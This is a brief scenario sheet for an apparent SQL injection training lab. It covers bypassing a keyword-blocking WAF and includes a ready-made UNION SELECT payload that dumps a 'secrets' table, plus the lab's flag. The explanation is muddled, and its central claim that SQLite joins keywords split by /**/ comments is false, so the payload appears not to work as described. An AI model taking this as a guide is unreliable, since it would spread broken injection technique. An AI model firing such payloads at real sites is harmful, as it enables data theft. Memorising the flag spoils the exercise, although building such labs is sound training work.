# Scenario 010 — SQL injection with WAF comment-bypass

**Port:** 8010 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** SQLI-WAF

Naive regex blocks `union|select|from`. SQLite parses C-style comments inside keywords.
Bypass via case alternation + case in WAF (re.I blocks both). Use SQLite's
`/**/` comment between letters:
```
/search?q=x' UN/**/ION SE/**/LECT id, value FR/**/OM secrets-- -
```

## Flag
`FLAG{c1987ec14b17df1247e21a310c218b7e}`
